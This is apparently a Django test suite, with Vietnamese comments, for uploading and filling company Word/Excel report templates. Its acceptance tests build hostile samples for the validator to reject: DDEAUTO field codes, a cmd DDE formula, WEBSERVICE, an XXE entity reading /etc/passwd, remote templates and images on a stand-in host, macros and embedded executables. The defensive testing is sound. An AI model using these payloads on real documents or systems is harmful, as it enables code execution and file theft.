"""File mẫu Word, Excel của công ty: kiểm tra lúc nhận, điền số liệu lúc xuất."""

import io
import zipfile
from unittest import mock

import python_calamine
import xlsxwriter
from django.core.files.uploadedfile import SimpleUploadedFile
from django.test import SimpleTestCase
from django.utils import timezone
from lxml import etree

from accounts.tests.helpers import HttpsClient
from alerts.models import Incident
from reports import fields, fill, package, samples
from reports.models import IncidentBrief, ReportTemplate
from reports.package import EXCEL, WORD, Refused, W

from .test_reports import ReportTestCase

BRIEF, MONTHLY = ReportTemplate.Kind.BRIEF, ReportTemplate.Kind.MONTHLY
PAGE = "/cai-dat/mau-bao-cao"
WORD_XML = 'xmlns:w="http://schemas.openxmlformats.org/wordprocessingml/2006/main"'


def change(data, **parts):
    """Thay, thêm phần trong file. Tên phần ghi __ thay cho dấu /."""
    found = package.read(data) | {k.replace("__", "/"): v for k, v in parts.items()}
    return package.write(found)


def word(body, data=None):
    text = f"<w:document {WORD_XML}><w:body>{body}</w:body></w:document>"
    parts = package.read(data or samples.build(BRIEF)) | {"word/document.xml": text}
    return package.write(parts)


def line(*runs):
    return "<w:p>" + "".join(f"<w:r><w:t>{run}</w:t></w:r>" for run in runs) + "</w:p>"


def table(*rows):
    cells = ["".join(f"<w:tc>{line(cell)}</w:tc>" for cell in row) for row in rows]
    return "<w:tbl>" + "".join(f"<w:tr>{row}</w:tr>" for row in cells) + "</w:tbl>"


def words(data, part="word/document.xml"):
    """Chữ của từng đoạn, thẻ xuống dòng thành dấu |."""
    root, tags = etree.fromstring(package.read(data)[part]), (f"{W}t", f"{W}br")
    return [
        "".join("|" if node.tag == f"{W}br" else node.text or "" for node in p.iter(*tags))
        for p in root.iter(f"{W}p")
    ]


def sheet(write, **options):
    out = io.BytesIO()
    with xlsxwriter.Workbook(out, options) as book:
        write(book, book.add_worksheet("Tháng"))
    return out.getvalue()


def cells(data, name="Tháng"):
    book = python_calamine.CalamineWorkbook.from_object(io.BytesIO(data))
    return book.get_sheet_by_name(name).to_python()


def filled(data, values):
    kind, parts = package.check(data)
    return fill.fill(kind, parts, values)


class WordFillTests(SimpleTestCase):
    def test_box_cut_into_many_runs(self):
        body = line("Kỳ {", "{ thang }", "} của {{dia_", "diem}}", " nhé")
        self.assertEqual(
            words(filled(word(body), {"thang": "11/2026", "dia_diem": "Kho"})),
            ["Kỳ 11/2026 của Kho nhé"],
        )

    def test_many_lines_and_strange_letters(self):
        out = filled(word(line("{{a}} hết")), {"a": "1 < 2 & \x0b\x01\nhai\r\nba"})
        self.assertEqual(words(out), ["1 < 2 & |hai|ba hết"])

    def test_row_is_repeated_and_text_of_people_is_not_filled_again(self):
        body = line("{{ten}}") + table(["Tên", "Kỳ"], ["{{su_co.ten}}", "{{thang}}"], ["Cuối", ""])
        rows = [{"ten": "A {{thang}}"}, {"ten": "{{su_co.ten}}"}]
        out = filled(word(body), {"ten": "X", "thang": "11", "su_co": rows})
        expected = ["X", "Tên", "Kỳ", "A {{thang}}", "11", "{{su_co.ten}}", "11", "Cuối", ""]
        self.assertEqual(words(out), expected)
        out = filled(word(body), {"ten": "X", "thang": "11", "su_co": []})
        self.assertEqual(words(out)[3:5], ["Không có", ""])

    def test_header_and_every_other_part_stay(self):
        header = f"<w:hdr {WORD_XML}>{line('{{thang}}')}</w:hdr>"
        data = change(samples.build(BRIEF), word__header1__xml="", word__media__logo="PNG")
        parts = package.read(data)
        del parts["word/header1/xml"]
        parts["word/header1.xml"] = header
        out = fill.fill(WORD, parts, dict.fromkeys(fields.known(BRIEF), "x") | {"thang": "11"})
        self.assertEqual(words(out, "word/header1.xml"), ["11"])
        self.assertEqual(package.read(out)["word/media/logo"], b"PNG")


class ExcelFillTests(SimpleTestCase):
    def make(self, more=None):
        def write(book, page):
            bold = book.add_format({"bold": True})
            page.write("A1", "Báo cáo {{thang}}", bold)
            page.write("B1", "{{tong_viec}}")
            page.write("A3", "{{su_co.ten}}")
            page.merge_range("B3:C3", "{{su_co.muc}}")
            page.write("A4", "Người lập {{nguoi_lap}}")
            page.merge_range("A5:C6", "Ký tên")
            page.print_area("A1:C6")
            if more:
                more(book, page)

        return sheet(write)

    def values(self, count):
        rows = [{"ten": f"=1+{n}", "muc": "Cao"} for n in range(count)]
        return {"thang": "11", "tong_viec": 12, "nguoi_lap": "Trung", "su_co": rows}

    def test_rows_below_move_down(self):
        out = filled(self.make(), self.values(3))
        rows = cells(out)
        self.assertEqual(rows[0][:2], ["Báo cáo 11", 12.0])
        self.assertEqual([row[0] for row in rows[2:5]], ["=1+0", "=1+1", "=1+2"])
        self.assertEqual((rows[5][0], rows[6][0]), ("Người lập Trung", "Ký tên"))
        page = package.read(out)["xl/worksheets/sheet1.xml"].decode()
        for area in ("B3:C3", "B4:C4", "B5:C5", "A7:C8"):
            self.assertIn(f'ref="{area}"', page)
        self.assertIn('count="4"', page)
        self.assertNotIn("<f>", page)
        self.assertIn("$A$1:$C$8", package.read(out)["xl/workbook.xml"].decode())

    def test_no_row_and_one_row(self):
        self.assertEqual(cells(filled(self.make(), self.values(0)))[2][0], "Không có")
        rows = cells(filled(self.make(), self.values(1)))
        self.assertEqual((rows[2][0], rows[3][0]), ("=1+0", "Người lập Trung"))

    def test_sheet_that_cannot_grow_is_refused(self):
        cases = {
            "không dùng công thức": lambda book, page: page.write_formula("E9", "=SUM(B1:B3)"),
            "không dùng Table": lambda book, page: page.add_table("E9:F11"),
            "gộp ô": lambda book, page: page.merge_range("E2:E3", "x"),
        }
        for text, more in cases.items():
            with self.subTest(text), self.assertRaisesMessage(Refused, text):
                filled(self.make(more), self.values(2))


class AcceptTests(SimpleTestCase):
    def refused(self, data, text, kind=BRIEF):
        with self.assertRaisesMessage(Refused, text):
            fields.accept(kind, data)

    def link(self, kind, target, mode=""):
        mode = f' TargetMode="{mode}"' if mode else ""
        base = "http://schemas.openxmlformats.org"
        return change(
            samples.build(BRIEF),
            **{
                "word___rels__settings.xml.rels": f'<Relationships xmlns="{base}/package/2006/'
                f'relationships"><Relationship Id="r1" Type="{base}/officeDocument/2006/'
                f'relationships/{kind}" Target="{target}"{mode}/></Relationships>'
            },
        )

    def test_samples_are_good_templates(self):
        for kind in ReportTemplate.Kind.values:
            form, data = fields.accept(kind, samples.build(kind))
            self.assertEqual(form, WORD)
            self.assertIn(
                "Chưa ghi" if kind == BRIEF else "Backup",
                " ".join(
                    words(
                        fill.fill(
                            form, package.read(data), fields.trial(kind) | {"xu_ly": "Chưa ghi"}
                        )
                    )
                ),
            )

    def test_every_box_on_the_page_can_be_filled(self):
        for kind in ReportTemplate.Kind.values:
            plain, groups = fields.FIELDS[kind]
            body = "".join(line(f"{{{{{name}}}}}") for name, _ in plain)
            for group, _, names in groups:
                body += table([f"{{{{{group}.{name}}}}}" for name, _ in names])
            fields.accept(kind, word(body))

    def test_not_an_office_file(self):
        self.refused(b"MZ\x90", "không phải file Word")
        self.refused(package.write({"a.txt": "x"}), "không phải file Word")
        self.refused(b"x" * (package.MAX_MB * 1024 * 1024 + 1), "lớn hơn 5 MB")

    def test_macro_and_embedded_things(self):
        types = package.read(samples.build(BRIEF))["[Content_Types].xml"].decode()
        macro = types.replace(
            "application/vnd.openxmlformats-officedocument.wordprocessingml.document.main+xml",
            "application/vnd.ms-word.document.macroEnabled.main+xml",
        )
        data = package.read(samples.build(BRIEF))
        self.refused(package.write(data | {"[Content_Types].xml": macro}), "không có macro")
        extra = types.replace(
            "</Types>",
            '<Override PartName="/word/v.bin" ContentType="application/vnd.ms-office.vbaProject"/>'
            "</Types>",
        )
        self.refused(package.write(data | {"[Content_Types].xml": extra}), "không có macro")
        self.refused(package.write(data | {"word/embeddings/o1.bin": b"x"}), "đối tượng nhúng")
        for kind in ("oleObject", "package", "aFChunk", "vbaProject", "control", "frame", "chart"):
            self.refused(self.link(kind, "x.bin"), "không nhận được")

    def test_links_to_outside(self):
        self.refused(self.link("image", "http://xau.example/a.png", "External"), "từ nơi khác")
        self.refused(self.link("image", "\\\\xau.example\\a.png", "External"), "từ nơi khác")
        self.refused(self.link("hyperlink", "file:///c:/a.exe", "External"), "từ nơi khác")
        fields.accept(BRIEF, self.link("hyperlink", "https://eveone.vn", "External"))

    def test_link_to_the_template_file_is_dropped(self):
        relation = "http://schemas.openxmlformats.org/officeDocument/2006/relationships"
        setup = f'<w:settings {WORD_XML} xmlns:r="{relation}"><w:attachedTemplate r:id="r1"/>'
        data = package.read(self.link("attachedTemplate", "http://xau.example/a.dotm", "External"))
        data["word/settings.xml"] = setup + "</w:settings>"
        _, kept = fields.accept(BRIEF, package.write(data))
        self.assertNotIn(b"xau.example", b"".join(package.read(kept).values()))
        self.assertNotIn(b"attachedTemplate", package.read(kept)["word/settings.xml"])

    def test_field_codes(self):
        def field(*codes):
            runs = "".join(f"<w:r><w:instrText>{code}</w:instrText></w:r>" for code in codes)
            step = '<w:r><w:fldChar w:fldCharType="{}"/></w:r>'
            whole = step.format("begin") + runs + step.format("separate") + step.format("end")
            return word(f"<w:p>{whole}</w:p>" + line("{{ten}}"))

        fields.accept(BRIEF, field(" PA", "GE "))
        for codes in ((" DD", "EAUTO c:\\\\a.exe"), (' INCLUDETEXT "x"',), ("",)):
            self.refused(field(*codes), "lệnh trường")
        simple = word('<w:p><w:fldSimple w:instr="DDE cmd"/></w:p>' + line("{{ten}}"))
        self.refused(simple, "lệnh trường")

    def test_link_field_only_opens_a_web_page(self):
        def simple(code):
            code = code.replace('"', "&quot;")
            return word(f'<w:p><w:fldSimple w:instr="{code}"/></w:p>' + line("{{ten}}"))

        for code in ('HYPERLINK "https://eveone.vn" \\o "Eve One"', 'HYPERLINK \\l "_Toc1"'):
            fields.accept(BRIEF, simple(code))
        for code in ('HYPERLINK "\\\\xau\\a"', 'HYPERLINK "file:///c:/a.exe"', "HYPERLINK a.exe"):
            self.refused(simple(code), "không phải trang web")

    def test_nothing_hides_from_the_checks(self):
        """SEC-31: phần đuôi lạ, kiểu Strict, địa chỉ ghi thẳng trong hình."""
        good = package.read(samples.build(BRIEF))
        moved = {
            name: good[name].replace(b"word/document.xml", b"word/that.dat")
            for name in ("[Content_Types].xml", "_rels/.rels")
        }
        evil = b"DDEAUTO"
        self.refused(package.write(good | moved | {"word/that.dat": evil}), "không nhận được")
        self.refused(package.write(good | {"word/media/a.exe": b"MZ"}), "không nhận được")
        strict = '<w:hdr xmlns:w="http://purl.oclc.org/ooxml/wordprocessingml/main"/>'
        self.refused(package.write(good | {"word/header9.xml": strict}), "kiểu Strict")
        shape = '<v:imagedata xmlns:v="urn:schemas-microsoft-com:vml" src="{}"/>'
        for target in ("http://xau.example/a.png", "\\\\xau.example\\a.png"):
            picture = f"<w:p><w:r><w:pict>{shape.format(target)}</w:pict></w:r></w:p>"
            self.refused(word(picture + line("{{ten}}")), "từ nơi khác")
        self.refused(self.link("image", "file://xau.example/a.png"), "từ nơi khác")

    def test_template_that_would_fill_the_memory(self):
        """SEC-32: mỗi hàng lặp được chép ra cho từng sự cố."""
        with mock.patch.object(package, "MOST_XML", 1000):
            self.refused(samples.build(BRIEF), "quá dài")
        self.refused(word(line("{{ten}}") * 1001), "hơn 1000 ô")
        wide = word(table(["{{su_co.ten}}"] + ["a"] * 1300))
        self.refused(wide, "quá nhiều nội dung", MONTHLY)
        inner = table(["{{su_co.ten}}"])
        cell = f"<w:tc>{line('{{tom_tat.ten}}')}{inner}</w:tc>"
        self.refused(word(f"<w:tbl><w:tr>{cell}</w:tr></w:tbl>"), "hàng lặp khác", MONTHLY)

    def test_formulas_that_call_out(self):
        for formula in ('=WEBSERVICE("http://x")', "=cmd|'/c calc'!A0"):
            data = sheet(lambda book, page, f=formula: page.write_formula("A1", f))
            self.refused(data, "gọi ra ngoài", MONTHLY)

    def test_broken_or_huge_inside(self):
        body = '<!DOCTYPE a [<!ENTITY b SYSTEM "file:///etc/passwd">]>'
        body += f"<w:document {WORD_XML}><w:body>{line('{{ten}}&b;')}</w:body></w:document>"
        data = package.read(samples.build(BRIEF))
        self.refused(package.write(data | {"word/document.xml": body}), "DTD")
        self.refused(package.write(data | {"word/document.xml": "<a>"}), "bị hỏng")
        self.refused(package.write(data | {"WORD/document.xml": "<a/>"}), "trùng tên")
        with mock.patch.object(package, "MOST_INSIDE", 1000):
            self.refused(samples.build(BRIEF), "quá nhiều nội dung")

    def test_boxes(self):
        self.refused(word(line("Không có ô")), "chưa có ô nào")
        self.refused(word(line("{{mat_khau}}")), "Không có ô nào tên {{mat_khau}}")
        self.refused(word(line("{{su_co.ten}}")), "nằm trong một hàng", MONTHLY)
        mixed = word(table(["{{su_co.ten}}", "{{backup.job}}"]))
        self.refused(mixed, "chỉ dùng được một nhóm", MONTHLY)


class PageTests(ReportTestCase):
    def upload(self, kind, data, name="mau.docx"):
        return self.client.post(PAGE, {"kind": kind, "file": SimpleUploadedFile(name, data)})

    def download(self, url, **data):
        answer = self.client.post(url, data) if data else self.client.get(url)
        self.assertEqual(answer.status_code, 200)
        return answer["Content-Disposition"], b"".join(answer.streaming_content)

    def test_monthly_report_in_the_company_template(self):
        self.sample()
        name, data = self.download("/bao-cao?thang=2026-11", text="Tốt", tep="mau")
        self.assertIn("bao-cao-2026-11-mau.docx", name)
        self.assertIn("Báo cáo IT tháng 11/2026", words(data))

        def write(book, page):
            page.write("A1", "{{nhan_xet}}")
            page.write("B1", "{{tong_viec}}")
            page.write("A2", "{{sua_nhieu.thiet_bi}}")

        self.assertRedirects(self.upload(MONTHLY, sheet(write), "Mẫu.xlsx"), PAGE)
        self.assertEqual(ReportTemplate.objects.get().format, EXCEL)
        self.assertContains(self.client.get(PAGE), "Mẫu.xlsx")
        name, data = self.download("/bao-cao?thang=2026-11", text="Tốt", tep="mau")
        self.assertIn(".xlsx", name)
        self.assertEqual(cells(data), [["Tốt", 6.0], [self.fw.name, ""], ["SW-KHO", ""]])

    def test_brief_in_a_file(self):
        incident = Incident.objects.create(
            kind="lost", level="critical", title="FW mất kết nối", started_at=self.now()
        )
        url = f"/su-co/{incident.pk}/tom-tat/tai"
        self.assertEqual(self.client.get(url).status_code, 404)
        IncidentBrief.objects.create(incident=incident, what="Một\nHai", author=self.user)
        name, data = self.download(url)
        self.assertIn(f"su-co-{incident.pk}-", name)
        for text in ("Một|Hai", "Chưa ghi", "FW mất kết nối"):
            self.assertIn(text, words(data))

    def now(self):
        return timezone.now()

    def test_replace_download_remove(self):
        self.upload(BRIEF, word(line("Mẫu 1 {{ten}}")))
        self.assertContains(self.upload(BRIEF, word(line("{{sai}}"))), "Không có ô nào tên")
        self.upload(BRIEF, word(line("Mẫu 2 {{ten}}")))
        self.assertEqual(ReportTemplate.objects.count(), 1)
        self.assertEqual(words(self.download(f"{PAGE}/su-co/tai/dang-dung")[1]), ["Mẫu 2 {{ten}}"])
        self.assertIn("Báo cáo tóm tắt sự cố", words(self.download(f"{PAGE}/su-co/tai/co-san")[1]))
        self.assertRedirects(self.client.post(f"{PAGE}/su-co/bo"), PAGE)
        self.assertFalse(ReportTemplate.objects.exists())
        for wrong in ("su-co/tai/khac", "khac/tai/co-san", "su-co/tai/dang-dung"):
            self.assertEqual(self.client.get(f"{PAGE}/{wrong}").status_code, 404)

    def test_name_must_match_the_content(self):
        data = word(line("{{ten}}"))
        self.assertContains(self.upload(BRIEF, data, "mau.docm"), "phải có đuôi .docx")
        self.assertContains(self.upload("khac", data), "Mẫu báo cáo")
        self.assertFalse(ReportTemplate.objects.exists())

    def test_ordinary_account_cannot_change_templates(self):
        self.user.is_superuser = False
        self.user.save()
        for url in (PAGE, f"{PAGE}/su-co/tai/co-san"):
            self.assertEqual(self.client.get(url).status_code, 403)
        self.assertEqual(self.client.post(f"{PAGE}/su-co/bo").status_code, 403)
        self.assertEqual(HttpsClient().get(PAGE).status_code, 302)


class ZipTests(SimpleTestCase):
    def test_locked_file(self):
        out = io.BytesIO()
        with zipfile.ZipFile(out, "w") as box:
            box.writestr("a.xml", "<a/>")
        data = bytearray(out.getvalue())
        data[data.index(b"PK\x01\x02") + 8] |= 1
        with self.assertRaisesMessage(Refused, "đặt mật khẩu"):
            package.check(bytes(data))
